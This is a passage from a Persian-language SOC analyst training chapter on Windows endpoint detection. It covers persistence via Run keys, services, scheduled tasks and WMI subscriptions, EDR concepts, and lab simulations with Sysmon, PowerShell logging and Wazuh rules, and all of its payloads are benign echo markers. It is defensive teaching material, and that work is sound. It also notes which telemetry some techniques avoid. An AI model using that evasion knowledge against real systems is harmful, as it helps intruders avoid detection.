| ‏scheduled task | ‏T1053.005 | فایل XML در `C:\Windows\System32\Tasks\` و کلیدهای `...\Schedule\TaskCache\Tree` و `Tasks` | ‏`svchost.exe -s Schedule` طبق trigger | برای task خود کاربر نه | ‏Security 4698 (و 4699 تا 4702)، TaskScheduler 106 و 140 و 141 و 200 و 201، Sysmon 11 و 13 |
| ‏WMI event subscription | ‏T1546.003 | ‏repository ‏WMI، namespace ‏`root\subscription` : یک `__EventFilter`، یک consumer و یک `__FilterToConsumerBinding` | ‏`WmiPrvSE.exe` (یا `scrcons.exe`) وقتی filter فعال شود | بله | ‏Sysmon 19، 20، 21، WMI-Activity 5861 |

#### Run key

ساده‌ترین و پرسروصداترین.
‏OneDrive، Teams، درایورها و نصب‌کننده‌ها هر روز Run key می‌نویسند.
پس خود «Run key عوض شد» یک alert نیست (rule ‏101721 با level 5).
‏alert روی داده‌ی value است : interpreter، مسیر user-writable، `-enc` (rule ‏101720).
‏Sysmon برای HKCU مسیر را به شکل `HKU\<SID>\...` می‌نویسد. ‏SID نشان می‌دهد Run key مال کدام کاربر است.

#### service

‏service جدید روی یک workstation کاربر عادی نادر است. روی سرور با نصب نرم‌افزار، عادی.
سه منبع برای یک اتفاق :
- ‏7045 در System : همیشه هست، بدون audit policy. ‏`ImagePath` را دارد. در 7045 ‏field ‏`ServiceName` در عمل display name را نشان می‌دهد؛ این را با یک تست در lab تأیید کن (بخش 10.4).
- ‏4697 در Security : به subcategory ‏Security System Extension نیاز دارد که در baseline ‏BASE-01 روشن است. نام حسابی که service را ساخت (`SubjectUserName`) را دارد. ‏7045 این را ندارد.
- ‏Sysmon 13 روی `ImagePath`، با `Image` برابر `services.exe`.
ابزارهای remote admin مثل PsExec برای اجرا یک service موقت می‌سازند. این هم در lateral movement مهاجم دیده می‌شود (L2-06).

#### scheduled task

دو راه ساختن، با telemetry متفاوت :

| راه | ‏Sysmon 1 | ‏4698 | ‏TaskScheduler 106 | ‏Sysmon 11 (فایل task) | ‏4103 |
|---|---|---|---|---|---|
| ‏`schtasks.exe /create` | دارد : `schtasks.exe` با command line کامل | دارد | دارد | ‏`svchost.exe` | ندارد |
| ‏`Register-ScheduledTask` در PowerShell یا COM از macro | **ندارد** | دارد | دارد | ‏`svchost.exe` | ‏`CommandInvocation(Register-ScheduledTask)` اگر module logging روشن باشد |

نتیجه : rule ای که فقط `schtasks.exe` را در Sysmon 1 می‌بیند، نیمی از task‌ها را نمی‌بیند.
منبع درست 4698 است. ‏`TaskContent` کل XML ِ task را دارد : action، argument، trigger و principal.
طبق مستند Microsoft، از Windows 10 نسخه‌ی 1903 به بعد، 4698 با Event Version 1 چند field اضافه دارد : `ClientProcessStartKey`، `ClientProcessId` (PID سازنده)، `ParentProcessId`، `RpcCallClientLocality` و `FQDN`. پس روی build ‏26100 باید باشند. معنی دقیق `RpcCallClientLocality` را در مستند پیدا نکردم (بخش 10.4).
‏4698 به subcategory ‏Other Object Access Events نیاز دارد که در baseline ‏BASE-01 روشن است.
نام task را جدی نگیر. مهاجم نامی انتخاب می‌کند که شبیه task‌های واقعی باشد : `OneDrive ...`، `GoogleUpdate...`، `Microsoft\Windows\...` (T1036.004).

#### WMI subscription

سه شیء لازم است :
- ‏`__EventFilter` : «کی». یک query ‏WQL، مثلاً «هر 60 ثانیه» یا «بعد از boot».
- ‏consumer : «چه». ‏`CommandLineEventConsumer` یک command اجرا می‌کند، `ActiveScriptEventConsumer` یک VBScript یا JScript.
- ‏`__FilterToConsumerBinding` : این دو را به هم وصل می‌کند. بدون binding هیچ چیزی اجرا نمی‌شود.

```mermaid
flowchart LR
  F["__EventFilter<br/>WQL : کی"] --> B["__FilterToConsumerBinding"]
  C["CommandLineEventConsumer<br/>چه"] --> B
  B --> W["WmiPrvSE.exe<br/>اجرای command با SYSTEM"]
  B -. "Sysmon 19، 20، 21" .-> S["telemetry"]
  B -. "WMI-Activity 5861" .-> S
```

این روش بی‌فایل است : چیزی در پوشه‌ی Startup یا Run key نیست، و command با SYSTEM اجرا می‌شود.
در یک شبکه‌ی کوچک، consumer دائمی تقریباً هیچ‌وقت عادی نیست. بعضی ابزارهای مدیریت و backup (SCCM، ابزار سازنده‌ی سخت‌افزار) consumer می‌سازند؛ اول baseline بگیر.
‏Sysmon 19 تا 21 به config نیاز دارد. ‏sysmon-modular آن‌ها را log می‌کند، ولی این را در config خودت چک کن (بخش 3.6).

### 2.8 مفاهیم EDR

‏EDR یعنی Endpoint Detection and Response.
‏Sysmon به‌علاوه‌ی Wazuh چیزی شبیه نیمه‌ی «Detection» یک EDR است. نیمه‌ی «Response» را ندارد.

یک EDR از چهار بخش ساخته می‌شود :

| بخش | چه می‌کند | منبع داده یا ابزار |
|---|---|---|
| ‏sensor | ‏telemetry endpoint را جمع می‌کند | ‏kernel callback برای process، thread، image load و registry، minifilter برای فایل، ETW (از جمله provider ‏Threat-Intelligence که فقط برای process‌های محافظت‌شده در دسترس است)، AMSI، و گاهی hook در user-mode |
| ‏detection | روی telemetry تصمیم می‌گیرد | ‏rule و IOC، رفتار (زنجیره‌ی چند event)، مدل ML، تحلیل cloud |
| ‏response | روی host عمل می‌کند | ‏isolate کردن شبکه با حفظ ارتباط با console، kill process، quarantine فایل، live response shell، جمع‌آوری artifact |
| ‏console و نگهداری | جست‌وجو، timeline، case | داده‌ی چند روز تا چند ماه، بسته به license |

مقایسه با lab این کتاب :

| قابلیت | ‏EDR تجاری (مثل Microsoft Defender for Endpoint) | ‏lab ‏(Sysmon + Wazuh + Defender AV) |
|---|---|---|
| ‏process tree | آماده در console | با query و `L1-07-Get-ProcessTree.ps1` |
| تغییر حافظه و injection | ‏ETW-TI و sensor kernel | محدود : Sysmon 8 و 10، بدون دید به patch حافظه |
| ‏AMSI | همه‌ی scan‌ها | فقط تشخیص‌های Defender (1116) |
| ‏isolate host | یک کلیک، ارتباط با console می‌ماند | دستی. ‏Wazuh active response یا firewall میزبان (بخش 10) |
| ‏live response | داخلی | ‏Velociraptor در L3-04 |
| جلوگیری | ‏block رفتاری، ASR | ‏Defender AV و ASR داخلی ویندوز |
| ‏tamper protection | دارد | ‏Sysmon را admin می‌تواند متوقف کند؛ سکوت source را با L1-02 و canary ‏L1-03 می‌گیری |

‏Microsoft Defender for Endpoint پولی و cloud است و در این lab نیست.
جایگزین open source در lab : Sysmon و Wazuh برای detection، Defender AV و ASR داخلی برای جلوگیری، Wazuh active response برای پاسخ ساده، و Velociraptor برای live response و hunt (L3-04).

سه چیز درباره‌ی EDR که در مصاحبه می‌پرسند :
- ‏EDR جادو نیست. با telemetry کار می‌کند و telemetry را می‌شود کور کرد. مهاجم‌ها driver آسیب‌پذیر می‌آورند تا callback‌های EDR را حذف کنند (BYOVD). این را در L3 می‌بینی.
- ‏alert ‏EDR هم triage می‌خواهد. یک «Suspicious PowerShell» از EDR همان سؤال‌های این فصل را دارد.
- ‏isolate کردن یک host تصمیم کسب‌وکاری است. روی یک سرور تولید، Tier 1 بدون runbook این کار را نمی‌کند.

### 2.9 روش triage یک alert endpoint

```mermaid
flowchart TB
  A["alert endpoint"] --> B["event خام را باز کن<br/>Image، OriginalFileName، User، CommandLine"]
  B --> C{"parent و ancestor<br/>منطقی‌اند؟"}
  C -->|"بله، با مدرک"| BTP["احتمال BTP<br/>مدرک مجوز را پیدا کن"]
  C -->|"نه یا نمی‌دانم"| D["encoded؟ decode یا 4104"]
  D --> E["بعد از process : child، Sysmon 3 و 22، 11، 4104 دوم"]
  E --> F["persistence : 13، 4698، 7045، 19 تا 21"]
  F --> G{"اجرای مخرب تأیید شد؟"}
  G -->|"بله"| TP["True Positive<br/>severity، scope، escalate"]
  G -->|"نه، rule اشتباه خواند"| FP["False Positive<br/>tuning request"]
  G -->|"نمی‌دانم یا سقف زمان"| U["Undetermined<br/>escalate"]
  BTP --> H["اگر تکراری : tuning با شرط دقیق"]
```

همین ترتیب در `L1-07-endpoint-triage-checklist.md` آمده.

## 3. SOC in Action

این بخش هر تکنیک را با ابزار داخلی ویندوز در lab اجرا می‌کند، telemetry آن را می‌خواند و تصمیم triage را می‌گیرد.
همه‌ی «payload»‌ها بی‌خطرند : `cmd.exe /d /c echo L107-SIM-<STEP>` یا `Write-Output`.
همین تست‌ها به شکل کامل‌تر در Atomic Red Team هستند. آن را در L3-03 کار می‌کنی.
تاریخ نمونه‌ها : پنجشنبه 17 دسامبر 2026.

### 3.1 توپولوژی و چیزی که این فصل به lab اضافه می‌کند

```mermaid
flowchart LR
  subgraph LAN["corp.internal : 10.10.10.0/24"]
    DC["DC01 10.10.10.10<br/>GPO L1-07-PowerShell-Logging"]
    W1["WS01 10.10.10.21<br/>m.ahmadi، agent 002<br/>Sysmon، PS logging، Defender"]
    W2["WS02 10.10.10.22<br/>s.rahimi، agent 004"]
    L["SRV-LNX01 10.10.10.30<br/>web server lab :8000<br/>تحلیل و decode"]
    WZ["Wazuh 10.10.10.50<br/>rule‌های 101700 تا 101799"]
    SO["so01 10.10.10.60<br/>Zeek، Suricata"]
  end
  DC -->|"GPO"| W1
  DC -->|"GPO"| W2
  W1 -->|"agent 1514/tcp"| WZ
  W2 -->|"agent 1514/tcp"| WZ
  W1 -->|"certutil و regsvr32 :8000"| L
  LAN -. "OVS mirror" .-> SO
```

‏attacker segment در این فصل لازم نیست. همه‌ی شبیه‌سازی‌ها روی خود WS01 اجرا می‌شوند.

| افزوده | چیست | فایل |
|---|---|---|
| ‏GPO ‏`L1-07-PowerShell-Logging` | ‏module logging و transcription برای PowerShell 5.1 و 7، ‏script block logging برای PowerShell 7، ‏ASR ‏Office child process در حالت Audit. ‏link به OU=Workstations و OU=Domain Controllers | `L1-07-New-PowerShellLoggingGpo.ps1` |
| ‏agent.conf گروه `windows` | ‏log کلاسیک `Windows PowerShell` (400، 403)، `PowerShellCore/Operational`، و query ‏Defender با 1121، 1122 و 1129 | `L1-07-wazuh-agent-windows-additions.xml` |
| ‏rule‌ها | ‏Wazuh ‏101700 تا 101742، و Sigma | `L1-07-wazuh-rules.xml`، `L1-07-sigma-rules.yml` |
| ‏web server موقت | ‏`python3 -m http.server` روی SRV-LNX01 پورت 8000، فقط حین تمرین | بخش 3.2 |
| ‏Word روی WS01 (اختیاری، پولی) | ‏Microsoft 365 Apps. فقط برای مسیر B بخش 3.4 و برای سناریوی بخش 4 | – |

این افزوده‌ها را در as-built ‏L1-03 در بخش «تنظیم‌های کلیدی» ثبت کن و نسخه‌ی سند را بالا ببر.

#### گام 1 : GPO روی DC01

روی DC01، PowerShell با دسترسی admin، با `CORP\t0.admin` :

```powershell
cd C:\Tools\L1-07
.\L1-07-New-PowerShellLoggingGpo.ps1 -WhatIf
.\L1-07-New-PowerShellLoggingGpo.ps1 -AsrAudit
```

- ‏`-WhatIf` : فقط نشان می‌دهد چه چیزی ساخته می‌شود.
- ‏`-AsrAudit` : rule ‏ASR ‏`d4f940ab-...` را با مقدار 2 (Audit) در همان GPO می‌گذارد.
- اسکریپت چک می‌کند که script block logging ‏5.1 در `BASE01-Audit-Baseline` هست و دوباره تنظیمش نمی‌کند.
- ‏`-TranscriptDir` پیش‌فرض `C:\ProgramData\PSTranscripts` است. محلی بودن آن یک ساده‌سازی lab است (بخش 10).

خروجی نمونه (ساختگی، خلاصه) :

```text
=== L1-07-PowerShell-Logging (6e2b0c91-5d7a-4f3e-a1c8-0b9d4e7f2a35) ===
HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging          EnableModuleLogging        1
HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging\ModuleNames *                       *
HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription          EnableTranscripting        1
...
HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules d4f940ab-401b-4efc-aadc-ad5f3c50688a 2
Script block logging (5.1): set in BASE01-Audit-Baseline. OK.
```

#### گام 2 : agent.conf و rule‌ها روی Wazuh

روی wazuh با root :

```bash
# agent.conf : بلوک‌های L1-07 را داخل <agent_config os="Windows"> بگذار و localfile قدیمی Defender از L1-05 را حذف کن
vi /var/ossec/etc/shared/windows/agent.conf
/var/ossec/bin/verify-agent-conf

cp /root/L1-07/L1-07-wazuh-rules.xml /var/ossec/etc/rules/
chown wazuh:wazuh /var/ossec/etc/rules/L1-07-wazuh-rules.xml && chmod 660 /var/ossec/etc/rules/L1-07-wazuh-rules.xml
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

- ‏`verify-agent-conf` اگر XML خراب باشد خطا می‌دهد. agent با agent.conf خراب config گروه را نمی‌گیرد.
- ‏`wazuh-analysisd -t` همه‌ی rule‌ها را parse می‌کند. اگر یک `if_sid` به rule ناموجود اشاره کند، همین‌جا خطا می‌گیری، نه بعد از restart.
- ‏L1-05 فقط Defender را جمع می‌کرد و rule ای برای 1121 و 1122 نبود. rule داخلی Wazuh هم برای این دو ID وجود ندارد (tag ‏v4.14.1 را خواندم). یعنی بدون rule ‏101742 این event‌ها با level 0 می‌آیند و در `wazuh-alerts-*` دیده نمی‌شوند.

#### گام 3 : تأیید روی WS01

روی WS01، PowerShell با دسترسی admin :

```powershell
gpupdate /force
gpresult /scope computer /r | Select-String -Pattern 'L1-07|BASE01'
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging',
                 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription',
                 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' |
  Format-List EnableModuleLogging, EnableTranscripting, OutputDirectory, EnableScriptBlockLogging
(Get-MpPreference).AttackSurfaceReductionRules_Ids
(Get-MpPreference).AttackSurfaceReductionRules_Actions
wevtutil gl Microsoft-Windows-PowerShell/Operational | Select-String maxSize
wevtutil sl Microsoft-Windows-PowerShell/Operational /ms:268435456
```

- ‏`AttackSurfaceReductionRules_Actions` برای این rule باید 2 باشد : Audit.
- اندازه‌ی پیش‌فرض `PowerShell/Operational` را حدود 15 MB به خاطر دارم (بخش 10.4). با module logging روشن، روی یک کلاینت فعال در چند روز پر می‌شود و قدیمی‌ترین event‌ها پاک می‌شوند. ‏256 MB برای lab کافی است.
- ‏`wevtutil sl` یک تنظیم محلی است. برای ده‌ها host آن را در یک GPO یا در اسکریپت startup ‏L1-03 بگذار (بخش 10).

تأیید end-to-end، روی WS01 :

```powershell
powershell.exe -NoProfile -Command "Write-Output L107-PSLOG-CHECK"
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4103,4104; StartTime=(Get-Date).AddMinutes(-2)} |
  Where-Object Message -match 'L107-PSLOG-CHECK' | Select-Object TimeCreated, Id, LevelDisplayName
Get-ChildItem C:\ProgramData\PSTranscripts -Recurse -Filter *.txt | Sort-Object LastWriteTime | Select-Object -Last 1 FullName
```

انتظار : یک 4104 و یک 4103، و یک فایل transcript در یک زیرپوشه‌ی تاریخ‌دار.
بعد در Wazuh، Threat Hunting، بازه‌ی 15 دقیقه :

```text
agent.name:WS01 and data.win.system.channel:"Microsoft-Windows-PowerShell/Operational"
```

اگر روی WS01 event هست ولی در Wazuh نیست، مشکل در agent.conf یا decoder است، نه در GPO. همان روش L1-02 بخش 3.9.
یک نکته : 4103 و 4104 عادی level 0 دارند و به `wazuh-alerts-*` نمی‌رسند. برای دیدن همه‌ی آن‌ها در lab باید archive را روشن کرده باشی یا یک rule دیداری مثل 100100 در BASE-01 بسازی. در غیر این صورت فقط event‌هایی را می‌بینی که یک rule ‏L1-07 یا داخلی روی آن‌ها fire کرده.

#### گام 4 : config ‏Sysmon را چک کن

روی WS01 :

```powershell
& 'C:\Windows\Sysmon64.exe' -c | Select-String -Pattern 'ProcessCreate|RegistryEvent|WmiEvent|FileCreate |DnsQuery|NetworkConnect' 
```

- ‏`-c` بدون فایل، config فعلی را چاپ می‌کند.
- باید rule group‌های `RegistryEvent` (برای 12 و 13) و `WmiEvent` (برای 19 تا 21) را ببینی. اگر `WmiEvent` نیست، بخش 3.6 فقط 5861 را خواهد داشت.
- مسیر `Sysmon64.exe` در نصب L1-03 همان `C:\Windows` است. اگر مطمئن نیستی، مسیر را از سرویس بخوان : `(Get-CimInstance Win32_Service -Filter "Name='Sysmon64'").PathName`.

### 3.2 آماده‌سازی تمرین

‏snapshot، روی Proxmox host با root :

```bash
bash /root/L1-03/L1-03-pve-snapshots.sh shutdown-all
bash /root/L1-03/L1-03-pve-snapshots.sh snapshot pre_L107_20261217 "before L1-07 simulations"
bash /root/L1-03/L1-03-pve-snapshots.sh start-all
```

‏baseline ‏persistence روی WS01، PowerShell با دسترسی admin :

```powershell
New-Item -ItemType Directory C:\Lab\L1-07 -Force | Out-Null
.\L1-07-Get-PersistenceSnapshot.ps1 -OutCsv C:\Lab\L1-07\persist-baseline.csv | Out-Null
```

‏web server موقت روی SRV-LNX01، فقط برای certutil و regsvr32 :

```bash
sudo mkdir -p /srv/l107
echo "L107-SIM benign file $(date -u +%FT%TZ)" | sudo tee /srv/l107/l107-benign.txt
cd /srv/l107 && python3 -m http.server 8000 --bind 10.10.10.30
```

- ‏`--bind 10.10.10.30` : فقط روی IP ‏LAN گوش می‌دهد.
- اگر ufw روشن است : `sudo ufw allow from 10.10.10.0/24 to any port 8000 proto tcp`. بعد از تمرین همان rule را با `sudo ufw delete allow from 10.10.10.0/24 to any port 8000 proto tcp` حذف کن.
- ‏http.server هر درخواست را با IP و مسیر در terminal چاپ می‌کند. این یک log سمت سرور برای تأیید است.
- بعد از تمرین با Ctrl+C ببندش.

اجرای شبیه‌سازی‌ها روی WS01 در دو نوبت.
نوبت اول با `CORP\m.ahmadi`، بدون elevation، چون مهاجم واقعی هم معمولاً با کاربر عادی شروع می‌کند :

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force
cd C:\Tools\L1-07
.\L1-07-Invoke-EndpointSim.ps1 -Technique EncodedPowerShell,FakeOfficeParent,Rundll32,Mshta,Regsvr32,CertutilDownload,CertutilDecode,RunKey,ScheduledTask,ScheduledTaskCim,AmsiTest
```

نوبت دوم با `CORP\it.admin` در PowerShell با دسترسی admin، برای دو مرحله‌ای که admin لازم دارند :

```powershell
.\L1-07-Invoke-EndpointSim.ps1 -Technique Service,WmiSubscription
```

- اسکریپت فقط روی WS01 و WS02 در دامنه‌ی corp.internal اجرا می‌شود و در غیر این صورت متوقف می‌شود.
- هر مرحله یک خط با زمان UTC و marker ‏`L107-SIM-<STEP>` در `C:\Lab\L1-07\sim-log.csv` می‌نویسد.
- ‏`Set-ExecutionPolicy -Scope Process` فقط همین session را عوض می‌کند. execution policy مرز امنیتی نیست (L1-03 بخش 3.10).

خلاصه‌ی اجرای نمونه (ساختگی) :

```text
TimeUtc                   Step               Marker
2026-12-17T10:05:12.701Z  EncodedPowerShell  L107-SIM-ENC
2026-12-17T10:06:40.233Z  FakeOfficeParent   L107-SIM-OFFICE
2026-12-17T10:08:03.910Z  Rundll32           L107-SIM-RUNDLL32
2026-12-17T10:09:15.402Z  Mshta              L107-SIM-MSHTA
2026-12-17T10:10:22.118Z  Regsvr32           L107-SIM-REGSVR32
2026-12-17T10:12:30.556Z  CertutilDownload   L107-SIM-CERTUTIL-DL
2026-12-17T10:13:05.871Z  CertutilDecode     L107-SIM-CERTUTIL-DECODE
2026-12-17T10:14:10.094Z  RunKey             L107-SIM-RUNKEY
2026-12-17T10:15:20.637Z  ScheduledTask      L107-SIM-TASK
2026-12-17T10:16:02.415Z  ScheduledTaskCim   L107-SIM-TASKCIM
2026-12-17T10:17:40.288Z  AmsiTest           L107-SIM-AMSI
2026-12-17T10:20:11.502Z  Service            L107-SIM-SERVICE
2026-12-17T10:21:30.947Z  WmiSubscription    L107-SIM-WMI
```

### 3.3 PowerShell رمزشده

‏ATT&CK v20.1 : T1059.001 و T1027.010.
کاری که مهاجم می‌کند : command را base64 می‌کند تا در command line خوانا نباشد و از مشکل quote فرار کند.
شبیه‌سازی : مرحله‌ی `EncodedPowerShell`. متن decode‌شده `Write-Output 'L107-SIM-ENC'; Get-Date -Format o` است.

‏Sysmon 1 (ساختگی) :

```text
Event ID 1 (ProcessCreate)        Computer: WS01.corp.internal
UtcTime:           2026-12-17 10:05:12.734
ProcessGuid:       {a3c1e2f0-1c58-6762-2b0a-000000003b00}
ProcessId:         5132
Image:             C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Description:       Windows PowerShell
OriginalFileName:  PowerShell.EXE
CommandLine:       "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA...
CurrentDirectory:  C:\Tools\L1-07\
User:              CORP\m.ahmadi
LogonId:           0x4A2F17
IntegrityLevel:    Medium
ParentProcessGuid: {a3c1e2f0-1c41-6762-270a-000000003b00}
ParentProcessId:   4720
ParentImage:       C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentCommandLine: "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
ParentUser:        CORP\m.ahmadi
```

‏base64 در این نمونه کوتاه شده. در event واقعی کامل است.

- ‏`VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA` همان `Write-Output` در UTF-16LE است. الگوی `A`‌های میانی را ببین.
- ‏parent یک PowerShell تعاملی است : کاربر خودش اجرا کرده. در حادثه‌ی واقعی parent جواب نصف سؤال است.
- ‏`IntegrityLevel: Medium` و `User` کاربر عادی : بدون elevation.

‏4104 همان لحظه (ساختگی) :

```text
Event ID 4104   Microsoft-Windows-PowerShell/Operational   Level: Verbose
TimeCreated:  2026-12-17T10:05:12.981Z     Computer: WS01.corp.internal
UserID:       S-1-5-21-1587564213-3092312768-3042459991-1142
Creating Scriptblock text (1 of 1):
Write-Output 'L107-SIM-ENC'; Get-Date -Format o

ScriptBlock ID: 0c6b8f2e-4d1a-4b7e-9f3c-2a5d7e1b8c40
Path:
```

- متن decode‌شده بدون هیچ ابزاری جلوی توست. این دلیل اصلی روشن بودن script block logging است.
- ‏`(1 of 1)` : همان `MessageNumber` و `MessageTotal`. اسکریپت‌های بزرگ چند تکه می‌شوند و باید با `ScriptBlockId` به هم بچسبند (`L1-07-Get-ScriptBlock.ps1`).
- ‏`Path` خالی : block از فایل نیامده؛ از `-Command`، `-EncodedCommand` یا `Invoke-Expression` آمده. برای اسکریپت از دیسک، مسیر فایل این‌جاست.
- ‏`UserID` یک SID است. ‏`...-1142` همان m.ahmadi است (BASE-03).

‏4103 (ساختگی، خلاصه) :

```text
Event ID 4103   Microsoft-Windows-PowerShell/Operational
ContextInfo:
        Severity = Informational
        Host Name = ConsoleHost
        Host Application = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA...
        Engine Version = 5.1.26100.1
        Command Name = Write-Output
        Command Type = Cmdlet
        User = CORP\m.ahmadi
Payload:
CommandInvocation(Write-Output): "Write-Output"
ParameterBinding(Write-Output): name="InputObject"; value="L107-SIM-ENC"
```

- ‏`Host Application` یک منبع دیگر برای command line کامل است، حتی اگر Sysmon نباشد.
- ‏`Payload` مقدار واقعی پارامتر را دارد. اگر مهاجم command را چند لایه پنهان کند، 4103 باز هم «چه cmdlet ای با چه مقداری» را می‌گوید.
- برای همین 4103 داده‌ی حساس بیشتری از 4104 دارد : password ای که به `-Credential` یا `ConvertTo-SecureString` داده شود، این‌جا دیده می‌شود.

‏log کلاسیک، event ‏400 (ساختگی، خلاصه) :

```text
Log Name: Windows PowerShell   Event ID: 400   Source: PowerShell
Engine state is changed from None to Available.
        NewEngineState=Available
        HostName=ConsoleHost
        HostVersion=5.1.26100.1
        HostApplication=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand VwBy...
        EngineVersion=5.1.26100.1
```

- ‏`EngineVersion` : اگر `2.0` بود، downgrade (rule ‏101734).
- ‏400 برای هر بار بالا آمدن engine است. یک host با ابزار مانیتورینگ PowerShell‌محور روزی هزاران 400 دارد.

‏alert در Wazuh (ساختگی، خلاصه‌ی JSON) :

```json
{
  "timestamp": "2026-12-17T10:05:13.102+0000",
  "rule": { "id": "101705", "level": 10, "description": "L1-07: encoded PowerShell command on WS01.corp.internal, parent C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe, user CORP\\m.ahmadi", "groups": ["local","l107","windows","sysmon","powershell_cmdline"], "mitre": { "id": ["T1059.001","T1027.010"] } },
  "agent": { "id": "002", "name": "WS01", "ip": "10.10.10.21" },
  "data": { "win": {
    "system": { "eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational", "computer": "WS01.corp.internal" },
    "eventdata": { "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "originalFileName": "PowerShell.EXE", "commandLine": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand VwBy...", "parentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "user": "CORP\\m.ahmadi", "integrityLevel": "Medium" } } }
}
```

- اگر روی همین event به‌جای 101705، rule داخلی 92057 آمد، یعنی parent هم PowerShell بوده و 92057 زودتر match کرده. چون 92057 در `if_sid` ‏101705 است، باید 101705 را به‌عنوان child آن ببینی. اگر ندیدی، shadowing است (L1-02 بخش 2.6) و با logtest چک کن.

query‌ها، Wazuh Threat Hunting :

```text
agent.name:WS01 and rule.groups:l107
rule.id:101705
data.win.system.eventID:4104 and agent.name:WS01
```

تأیید TP در دنیای واقعی، نه در lab :
- متن decode‌شده چه می‌کند؟ دانلود، اجرا، تغییر تنظیم امنیتی، persistence؟
- ‏parent کیست؟ کاربر، Office، task، service، یک ابزار مدیریتی شناخته‌شده؟
- بعدش چه شد؟ Sysmon 3 و 22، child process، 4104 بعدی.

در lab، verdict ‏Benign True Positive است : رفتار واقعاً رخ داد و rule درست fire کرد، ولی یک تست ثبت‌شده بود. مدرکش `sim-log.csv` و snapshot ‏`pre_L107_20261217` است.

### 3.4 Office که PowerShell اجرا می‌کند

‏ATT&CK v20.1 : T1204.002، T1059.005، T1059.001، و T1566.001 اگر از email آمده باشد.
دو مسیر داری. مسیر A بدون Office است و همیشه کار می‌کند. مسیر B ‏Office واقعی لازم دارد.

#### مسیر A : parent جعلی

مرحله‌ی `FakeOfficeParent` یک کپی از `cmd.exe` با نام `WINWORD.EXE` در `C:\Lab\L1-07` می‌سازد و با آن PowerShell رمزشده را اجرا می‌کند.
هدف دو چیز است : telemetry ‏«Office ‏→ PowerShell» را بدون Office ببینی، و یاد بگیری چرا مسیر و `OriginalFileName` مهم‌اند.

‏Sysmon 1 ِ خود `WINWORD.EXE` جعلی (ساختگی، خلاصه) :

```text
Event ID 1    UtcTime: 2026-12-17 10:06:40.402   ProcessId: 6020
Image:            C:\Lab\L1-07\WINWORD.EXE
Description:      Windows Command Processor
OriginalFileName: Cmd.Exe
CommandLine:      C:\Lab\L1-07\WINWORD.EXE /d /c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA..."
ParentImage:      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
User:             CORP\m.ahmadi
```

و child آن :

```text
Event ID 1    UtcTime: 2026-12-17 10:06:40.519   ProcessId: 6188
Image:            C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine:      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA...
ParentProcessId:  6020
ParentImage:      C:\Lab\L1-07\WINWORD.EXE
```

‏alert‌های Wazuh :

| زمان | ‏rule | ‏level | روی کدام event | چرا |
|---|---|---|---|---|
| 10:06:40 | 101702 | 12 | ‏WINWORD.EXE جعلی | نام Office، مسیر غیر Office |
| 10:06:40 | 101701 | 14 | ‏powershell.exe | ‏parent با نام Office، child ‏PowerShell با `-WindowStyle Hidden` و `-EncodedCommand` |

درس این مسیر :
- ‏rule ‏101700 و 101701 فقط به انتهای `ParentImage` نگاه می‌کنند. یک binary با نام Word از هر مسیری آن‌ها را fire می‌کند.
- در حادثه‌ی واقعی هم همین را چک کن : `ParentImage` باید زیر `C:\Program Files\Microsoft Office\` باشد. اگر نبود، با masquerading طرفی (T1036.005)، نه با macro.
- ‏`OriginalFileName: Cmd.Exe` و `Description: Windows Command Processor` دروغ نام فایل را لو می‌دهند.

#### مسیر B : Word واقعی با macro بی‌خطر

پیش‌نیاز : Microsoft 365 Apps روی WS01. این محصول پولی است.
جایگزین open source : LibreOffice هم macro ‏Basic دارد و می‌تواند `Shell` اجرا کند، ولی parent در آن `soffice.bin` است و rule‌های Office را تست نمی‌کند. برای تست rule همان مسیر A کافی است.

با `CORP\m.ahmadi` روی WS01 :

1. ‏Word، سند خالی، `Alt+F11`، File، Import File، فایل `L1-07-benign-macro.bas`.
2. ذخیره به‌صورت `C:\Lab\L1-07\L107-macro-test.docm`. Word را ببند.
3. فایل را باز کن و روی نوار زرد «Enable Content» بزن. فایل محلی است و MotW ندارد، پس block macro اینترنتی اعمال نمی‌شود.

‏macro فقط `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ZQBjAGgAbwAgAEwAMQAwADcATQBBAEMAUgBPAA==` را اجرا می‌کند که decode آن `echo L107MACRO` است.
قبل از اجرا خودت decode کن :

```bash
